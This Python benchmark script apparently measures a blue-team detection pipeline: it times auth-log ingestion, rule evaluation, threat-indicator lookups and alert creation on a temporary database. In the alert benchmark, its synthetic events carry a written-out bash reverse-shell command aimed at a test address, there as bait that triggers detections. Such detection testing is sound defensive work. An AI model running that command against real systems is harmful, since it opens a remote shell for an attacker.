#!/usr/bin/env python3
"""Reproducible blue-team pipeline benchmarks (stdlib only, offline).

Measures the real local pipeline on a temporary SQLite database:

  1. streaming telemetry ingestion throughput (auth.log lines -> events)
  2. detection-evaluation latency per event (Sigma + baseline + correlation +
     threat-intel + fusion)
  3. IOC enrichment/lookup latency against a populated indicator store
  4. alert-creation latency under a burst of alerting events
  5. process CPU time, peak RSS and on-disk DB growth

Usage:
    python3 benchmarks/bench_blue.py [--events 2000] [--iocs 2000] [--json]

The results are measurements of this host and workload only; thresholds are
never hard-coded into the tool.  See docs/PERFORMANCE_BENCHMARKS.md.
"""
from __future__ import annotations

import argparse
import json
import os
import resource
import sys
import tempfile
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from agentic_kali.detect import DetectionEngine, ScopeResolver
from agentic_kali.detect.connectors import parse_auth_line
from agentic_kali.detect.pipeline import ingest_stream
from agentic_kali.detect.schema import canonical_event, event_dedupe_id
from agentic_kali.security import Scope, ScopeManager
from agentic_kali.store import Store

ASSET = "10.0.0.5"


class _Ctx:
    def __init__(self, store, sm):
        self.store = store
        self.scope_manager = sm
        self.egress = None
        self.governor = None
        self.settings = None
        self.router = None


def _tmpdir() -> tempfile.TemporaryDirectory:
    base = "/tmp/opencode"
    if os.path.isdir(base):
        return tempfile.TemporaryDirectory(prefix="blue-bench-", dir=base)
    return tempfile.TemporaryDirectory(prefix="blue-bench-")


def _db_bytes(store) -> int:
    try:
        p = store.path if hasattr(store, "path") else None
        if p and Path(p).exists():
            return Path(p).stat().st_size
    except Exception:
        pass
    return 0


def _rss_kb() -> int:
    try:
        for line in Path("/proc/self/status").read_text().splitlines():
            if line.startswith("VmRSS:"):
                return int(line.split()[1])
    except Exception:
        pass
    return int(resource.getrusage(resource.RUSAGE_SELF).ru_maxrss)


def _seed_store(tmp: Path, events: int):
    st = Store(tmp / "bench.db")
    sm = ScopeManager(Scope(allowed_ips=["10.0.0.0/24"], allow_localhost=True))
    ctx = _Ctx(st, sm)
    scope = ScopeResolver(ctx=ctx, store=st)
    eng = DetectionEngine(st, ctx=ctx, scope=scope)
    return st, ctx, sm, eng


def bench_ingest(events: int, tmp: Path) -> dict:
    st, ctx, sm, eng = _seed_store(tmp, events)
    try:
        base_ts = 1_800_000_000.0
        lines = []
        for i in range(events):
            ip = f"203.0.113.{(i % 200) + 1}"
            ts = base_ts + (i // 50) * 1.0
            # timestamp is not parsed by auth parser -> inject via source lines' text
            lines.append(f"Jan  1 00:00:00 host sshd[{1000 + i % 500}]: "
                         f"Failed password for invalid user u{i % 40} from {ip} port {40000 + i % 1000} ssh2")
        db0 = _db_bytes(st)
        cpu0 = time.process_time()
        t0 = time.perf_counter()
        res = ingest_stream(st, iter(lines), kind="auth", source_id="bench-auth",
                            engine=eng, batch_size=100)
        wall = time.perf_counter() - t0
        cpu = time.process_time() - cpu0
        db1 = _db_bytes(st)
        return {
            "events_requested": events,
            "lines": res["lines"],
            "events_parsed": res["events"],
            "new_events": res["new_events"],
            "alerts": len(res["alerts"]),
            "detections": len(res["detections"]),
            "malformed": res["malformed"],
            "wall_s": round(wall, 4),
            "events_per_sec": round(res["events"] / wall, 1) if wall > 0 else 0.0,
            "cpu_s": round(cpu, 4),
            "db_growth_bytes": max(0, db1 - db0),
            "rss_kb": _rss_kb(),
        }
    finally:
        st.close()


def bench_detection(events: int, tmp: Path) -> dict:
    st, ctx, sm, eng = _seed_store(tmp, events)
    try:
        base_ts = 1_800_100_000.0
        evs = []
        for i in range(events):
            ts = base_ts + i * 0.01
            ev = canonical_event(
                ts=ts, source_id="bench-eval", source_kind="bench",
                provenance="benchmark", category="process", action="exec",
                outcome="success", severity="low", host=ASSET, asset=ASSET,
                user=f"user{i % 25}", process="/usr/bin/printf",
                message=f"benign command {i}",
            )
            ev["id"] = event_dedupe_id("bench-eval", ts, str(i), ASSET)
            evs.append(ev)
        t0 = time.perf_counter()
        res = eng.evaluate(evs)
        wall = time.perf_counter() - t0
        return {
            "events": len(evs),
            "wall_s": round(wall, 4),
            "ms_per_event": round((wall / max(1, len(evs))) * 1000.0, 3),
            "events_per_sec": round(len(evs) / wall, 1) if wall > 0 else 0.0,
            "signals": len(res.get("signals") or []),
            "rules_loaded": len(eng.rules),
        }
    finally:
        st.close()


def bench_ioc(iocs: int, lookups: int, tmp: Path) -> dict:
    from agentic_kali.detect.threat_intel import ThreatIntel
    st, ctx, sm, eng = _seed_store(tmp, iocs)
    try:
        now = time.time()
        for i in range(iocs):
            if i % 3 == 0:
                st.upsert_threat_indicator(f"198.51.{(i // 250) % 250}.{i % 250}", "ip",
                                           source="bench-feed", confidence=0.8,
                                           expires_at=now + 3600)
            elif i % 3 == 1:
                st.upsert_threat_indicator(f"bad{i}.example.test", "domain",
                                           source="bench-feed", confidence=0.8,
                                           expires_at=now + 3600)
            else:
                st.upsert_threat_indicator(f"{i:064x}"[:64], "hash",
                                           source="bench-feed", confidence=0.8,
                                           expires_at=now + 3600)
        ti = ThreatIntel(st)
        ti.refresh(force=True, now=now)
        hot = {"src_ip": "198.51.0.0", "dst_ip": "10.0.0.5",
               "asset": ASSET, "metadata": {"domain": "bad1.example.test"}}
        cold = {"src_ip": "203.0.113.99", "dst_ip": "10.0.0.5",
                "asset": ASSET, "metadata": {"domain": "clean.example.test"}}
        t0 = time.perf_counter()
        hot_hits = 0
        for _ in range(lookups):
            r = ti.enrich_event(hot, now=now)
            hot_hits += len(r["hits"])
        hot_wall = time.perf_counter() - t0
        t0 = time.perf_counter()
        cold_hits = 0
        for _ in range(lookups):
            r = ti.enrich_event(cold, now=now)
            cold_hits += len(r["hits"])
        cold_wall = time.perf_counter() - t0
        return {
            "indicators": iocs,
            "lookups": lookups,
            "hot_hits": hot_hits,
            "cold_hits": cold_hits,
            "cache_entries": len(ti._by_key),
            "hot_lookup_us": round(hot_wall / max(1, lookups) * 1e6, 2),
            "cold_lookup_us": round(cold_wall / max(1, lookups) * 1e6, 2),
            "hot_lookups_per_sec": round(lookups / hot_wall, 1) if hot_wall > 0 else 0.0,
        }
    finally:
        st.close()


def bench_alerts(alerts: int, tmp: Path) -> dict:
    st, ctx, sm, eng = _seed_store(tmp, alerts)
    try:
        base_ts = 1_800_200_000.0
        evs = []
        for i in range(alerts):
            ts = base_ts + i * 30.0
            addr = f"198.18.{i // 200}.{(i % 200) + 1}"
            ev = canonical_event(
                ts=ts, source_id="bench-alert", source_kind="bench",
                provenance="benchmark", category="process", action="exec",
                outcome="success", severity="critical", host=ASSET, asset=ASSET,
                user="root", process="bash",
                message="bash -i >& /dev/tcp/198.18.0.1/4444 0>&1",
                raw_preview=f"reverse shell {i}",
            )
            ev["id"] = event_dedupe_id("bench-alert", ts, str(i), ASSET)
            evs.append(ev)
        t0 = time.perf_counter()
        res = eng.ingest(evs, source_id="bench-alert")
        wall = time.perf_counter() - t0
        n_alerts = len(res.get("alerts") or [])
        return {
            "events": len(evs),
            "alerts": n_alerts,
            "detections": len(res.get("detections") or []),
            "wall_s": round(wall, 4),
            "ms_per_alert": round((wall / max(1, n_alerts)) * 1000.0, 3),
            "events_per_sec": round(len(evs) / wall, 1) if wall > 0 else 0.0,
        }
    finally:
        st.close()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--events", type=int, default=2000)
    ap.add_argument("--iocs", type=int, default=2000)
    ap.add_argument("--lookups", type=int, default=2000)
    ap.add_argument("--alerts", type=int, default=200)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    with _tmpdir() as d1, _tmpdir() as d2, _tmpdir() as d3, _tmpdir() as d4:
        out = {
            "host": {
                "python": sys.version.split()[0],
                "platform": sys.platform,
            },
            "ingest": bench_ingest(args.events, Path(d1)),
            "detection": bench_detection(args.events, Path(d2)),
            "ioc": bench_ioc(args.iocs, args.lookups, Path(d3)),
            "alerts": bench_alerts(args.alerts, Path(d4)),
            "rss_kb": _rss_kb(),
            "cpu_s": round(time.process_time(), 3),
        }
    if args.json:
        print(json.dumps(out, indent=2, sort_keys=True))
    else:
        for section in ("ingest", "detection", "ioc", "alerts"):
            print(f"[{section}]")
            for k, v in out[section].items():
                print(f"  {k}: {v}")
        print(f"[process] rss_kb={out['rss_kb']} cpu_s={out['cpu_s']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
